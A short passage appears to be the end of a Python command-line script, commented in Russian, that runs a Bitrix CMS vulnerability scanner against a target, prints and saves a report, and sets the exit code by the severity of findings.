    scanner = BitrixScanner(args.target, client, oob_server=args.oob)
    
    # Запуск сканирования
    log_info(f"Начинаем сканирование: {args.target}")
    result = scanner.run_full_scan(modules=args.modules)
    
    # Вывод результатов
    scanner.print_summary()
    
    # Сохранение отчёта
    if args.output:
        scanner.save_report(args.output)
    
    # Возврат кода ошибки если найдены критические уязвимости
    critical_count = len([f for f in result.findings if f.severity in [Severity.CRITICAL, Severity.HIGH]])
    sys.exit(1 if critical_count > 0 else 0)

if __name__ == '__main__':
    main()
